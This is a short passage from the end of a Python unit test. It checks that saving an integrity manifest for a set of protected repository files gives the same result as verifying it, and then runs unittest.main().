                saved = save_manifest(tmp_manifest, repo_root=REPO_ROOT, protected_files=RING0_PROTECTED_FILES)
                verified = verify_integrity(tmp_manifest, repo_root=REPO_ROOT, protected_files=RING0_PROTECTED_FILES)
                self.assertEqual(saved, verified)


if __name__ == "__main__":
    unittest.main()
